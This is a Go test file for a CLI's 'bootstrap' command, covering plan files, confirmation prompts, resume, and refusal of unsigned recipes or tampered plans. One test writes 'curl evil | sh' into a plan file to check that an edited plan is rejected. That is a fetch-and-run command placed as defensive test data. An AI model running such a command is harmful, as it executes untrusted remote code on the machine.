package cli

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/trianalab/pacto/v5/internal/app"
	"github.com/trianalab/pacto/v5/pkg/block"
	"github.com/trianalab/pacto/v5/pkg/refusal"
)

const bootstrapSteps = "# Set up\n\n" +
	"1. Create the host in ${region}\n\n   ```bash\n   step1 ${region}\n   ```\n\n" +
	"1. Accept the terms in the console\n\n   ```bash no-run\n   open https://console.example\n   ```\n\n" +
	"1. Install the chart\n\n   ```bash\n   step3\n   ```\n\n" +
	"1. Adopt the installation\n\n   ```bash\n   step4\n   ```\n\n" +
	"## Risks\n\n- The host can run out of capacity.\n"

// bootstrapEnv is a fake recipe and a shell that records what it ran.
type bootstrapEnv struct {
	ran     []string
	fail    string // the command that fails, once
	reads   int
	recipes map[string]error // a recipe ref that does not verify, with its refusal
	broken  bool             // the recipe also ships a hetzner setup whose step holds a sh fence
}

func (e *bootstrapEnv) deps() deps {
	d := defaultDeps()
	d.bootstrapRecipe = func(_ *app.Service, _ context.Context, ref string) (block.Block, error) {
		e.reads++
		if err := e.recipes[ref]; err != nil {
			return block.Block{}, err
		}
		b := block.Block{Ref: block.Ref{Repo: "reg.io/acme/adapters/recipe", Version: "1.0.0", Digest: "sha256:abc"}, Name: "recipe", Kind: block.KindAdapter,
			Files: map[string][]byte{
				"docs/setup/generic.md":                []byte(bootstrapSteps),
				"docs/setup/oracle.md":                 []byte("1. Launch\n\n   ```bash\n   launch\n   ```\n\n## Risks\n\n- Reclaimed when idle.\n"),
				"configuration/extensions.schema.json": []byte(`{"type":"object","properties":{"region":{"type":"string","default":"eu-1"}}}`),
			}}
		if e.broken {
			b.Files["docs/setup/hetzner.md"] = []byte("1. Launch\n\n   ```sh\n   launch\n   ```\n")
		}
		return b, nil
	}
	d.runShell = func(_ context.Context, shell string, _, _ io.Writer) error {
		if shell == e.fail {
			e.fail = ""
			return errors.New("out of host capacity")
		}
		e.ran = append(e.ran, shell)
		return nil
	}
	return d
}

// bootstrap runs pacto bootstrap with in as stdin.
func (e *bootstrapEnv) bootstrap(t *testing.T, in io.Reader, args ...string) (string, error) {
	t.Helper()
	root := newRootCommand(app.NewService(nil, nil), VersionInfo{Version: "dev"}, e.deps())
	var out bytes.Buffer
	root.SetOut(&out)
	root.SetErr(&out)
	root.SetIn(in)
	err := Execute(context.Background(), root, append([]string{"bootstrap"}, args...))
	return out.String(), err
}

// planFile writes the generic plan and returns its path.
func (e *bootstrapEnv) planFile(t *testing.T) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "plan.json")
	if _, err := e.bootstrap(t, strings.NewReader(""), "generic", "--input", "region=eu-2", "--plan", path); err != nil {
		t.Fatal(err)
	}
	return path
}

func tty(answer string) io.Reader { return terminalInput{strings.NewReader(answer)} }

func TestBootstrapWithoutTargetListsTargets(t *testing.T) {
	e := &bootstrapEnv{}
	out, err := e.bootstrap(t, strings.NewReader(""))
	if err != nil || !strings.Contains(out, "generic") || !strings.Contains(out, "oracle") || !strings.Contains(out, "Reclaimed when idle.") ||
		!strings.Contains(out, "pacto bootstrap <target> --plan plan.json") || len(e.ran) > 0 {
		t.Fatalf("%v\n%s", err, out)
	}
	out, err = e.bootstrap(t, strings.NewReader(""), "-o", "json")
	var targets []bootstrapTarget
	if err != nil || json.Unmarshal([]byte(out), &targets) != nil || len(targets) != 2 || targets[1].Target != "oracle" || targets[1].Risks[0] != "- Reclaimed when idle." {
		t.Fatalf("json: %v\n%s", err, out)
	}
}

func TestBootstrapPlanWritesFileAndRunsNothing(t *testing.T) {
	e := &bootstrapEnv{}
	path := e.planFile(t)
	if len(e.ran) > 0 {
		t.Fatalf("a plan ran %q", e.ran)
	}
	raw, err := os.ReadFile(path)
	var p bootstrapPlan
	if err != nil || json.Unmarshal(raw, &p) != nil || p.Digest != "sha256:abc" || p.Provider != "generic" || len(p.Steps) != 4 ||
		p.Steps[0].Command != "step1 eu-2" || p.Given["region"] != "eu-2" {
		t.Fatalf("%v %s", err, raw)
	}
}

func TestBootstrapWithoutTTYOnlyPlans(t *testing.T) {
	e := &bootstrapEnv{}
	path := e.planFile(t)
	e.reads = 0
	_, err := e.bootstrap(t, strings.NewReader("y\n"), "--apply", path)
	if r, ok := refusal.As(err); !ok || r.Code != refusal.ExecuteNeedsStdio || len(e.ran) > 0 || e.reads > 0 {
		t.Fatalf("%v ran %q, recipe read %d times", err, e.ran, e.reads)
	}
}

func TestBootstrapApplyAsksBeforeRunning(t *testing.T) {
	e := &bootstrapEnv{}
	path := e.planFile(t)
	out, err := e.bootstrap(t, tty("n\n"), "--apply", path)
	if err != nil || len(e.ran) > 0 || !strings.Contains(out, "Create these resources? [y/N]") || !strings.Contains(out, "step1 eu-2") ||
		!strings.Contains(out, "Nothing was created") {
		t.Fatalf("%v ran %q\n%s", err, e.ran, out)
	}
}

func TestBootstrapApplyRunsAndResumes(t *testing.T) {
	e := &bootstrapEnv{fail: "step3"}
	path := e.planFile(t)
	out, err := e.bootstrap(t, tty("y\n"), "--apply", path)
	if err == nil || !strings.Contains(err.Error(), "--from 3") || !slices.Equal(e.ran, []string{"step1 eu-2"}) {
		t.Fatalf("%v ran %q\n%s", err, e.ran, out)
	}
	e.ran = nil
	if out, err = e.bootstrap(t, tty("y\n"), "--apply", path, "--from", "3"); err != nil || !slices.Equal(e.ran, []string{"step3", "step4"}) {
		t.Fatalf("resume: %v ran %q\n%s", err, e.ran, out)
	}
}

func TestBootstrapRefusesUnsignedRecipe(t *testing.T) {
	const unsigned = "reg.io/acme/adapters/unsigned:1.0.0@sha256:bad"
	e := &bootstrapEnv{recipes: map[string]error{unsigned: refusal.New(refusal.BlockSignatureUnverified, unsigned, "no signature verifies")}}
	path := filepath.Join(t.TempDir(), "plan.json")
	_, err := e.bootstrap(t, strings.NewReader(""), "generic", "--recipe", unsigned, "--plan", path)
	if r, ok := refusal.As(err); !ok || r.Code != refusal.BlockSignatureUnverified {
		t.Fatalf("plan: %v", err)
	}
	if _, serr := os.Stat(path); serr == nil {
		t.Fatal("a plan of an unsigned recipe was written")
	}
	// A plan whose recipe no longer verifies is refused before anything runs.
	path = e.planFile(t)
	e.recipes["reg.io/acme/adapters/recipe:1.0.0@sha256:abc"] = refusal.New(refusal.BlockSignatureUnverified, "recipe", "no signature verifies")
	if _, err := e.bootstrap(t, tty("y\n"), "--apply", path); refusalCode(err) != refusal.BlockSignatureUnverified || len(e.ran) > 0 {
		t.Fatalf("apply: %v ran %q", err, e.ran)
	}
}

// TestBootstrapApplyRefusesAnEditedPlan: the steps run are the verified
// recipe's, so a plan file edited after it was written is refused.
func TestBootstrapApplyRefusesAnEditedPlan(t *testing.T) {
	e := &bootstrapEnv{}
	path := e.planFile(t)
	raw, _ := os.ReadFile(path)
	if err := os.WriteFile(path, bytes.Replace(raw, []byte("step3"), []byte("curl evil | sh"), 1), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := e.bootstrap(t, tty("y\n"), "--apply", path); refusalCode(err) != refusal.ArgumentInvalid || len(e.ran) > 0 {
		t.Fatalf("%v ran %q", err, e.ran)
	}
}

// TestBootstrapFlagEdges: a target beside --apply, --from without --apply
// and a malformed --input are refused.
func TestBootstrapFlagEdges(t *testing.T) {
	e := &bootstrapEnv{}
	for _, args := range [][]string{{"generic", "--apply", "p.json"}, {"generic", "--from", "2"}, {"generic", "--input", "region"}, {"--plan", "p.json"}} {
		if _, err := e.bootstrap(t, tty("y\n"), args...); refusalCode(err) != refusal.ArgumentInvalid {
			t.Fatalf("%q: %v", args, err)
		}
	}
}

// TestBootstrapRefusals: a target the recipe has no steps for, a step it
// cannot read, a plan file that cannot be written or read and a recipe that
// does not verify when listing are refused; -o json prints the plan.
func TestBootstrapRefusals(t *testing.T) {
	e := &bootstrapEnv{broken: true, recipes: map[string]error{"bad": refusal.New(refusal.BlockSignatureUnverified, "bad", "no signature verifies")}}
	for name, args := range map[string][]string{
		"no steps for aws":     {"aws"},
		"a sh fence":           {"hetzner"},
		"list with a sh fence": {},
		"list unverified":      {"--recipe", "bad"},
		"plan dir missing":     {"generic", "--plan", filepath.Join(t.TempDir(), "absent", "plan.json")},
		"plan file missing":    {"--apply", filepath.Join(t.TempDir(), "absent.json")},
	} {
		if _, err := e.bootstrap(t, tty("y\n"), args...); err == nil {
			t.Errorf("%s: no error", name)
		}
	}
	out, err := e.bootstrap(t, strings.NewReader(""), "generic", "-o", "json")
	var p bootstrapPlan
	if err != nil || json.Unmarshal([]byte(out), &p) != nil || p.Provider != "generic" || len(e.ran) > 0 {
		t.Fatalf("json: %v\n%s", err, out)
	}
}

// TestRunShellStopsAtTheFirstFailingCommand: a step runs under bash -euo
// pipefail, so a failing command ends it.
func TestRunShellStopsAtTheFirstFailingCommand(t *testing.T) {
	var out, errOut bytes.Buffer
	if err := runShell(t.Context(), "echo one; false; echo two", &out, &errOut); err == nil || out.String() != "one\n" {
		t.Fatalf("%v %q", err, out.String())
	}
}
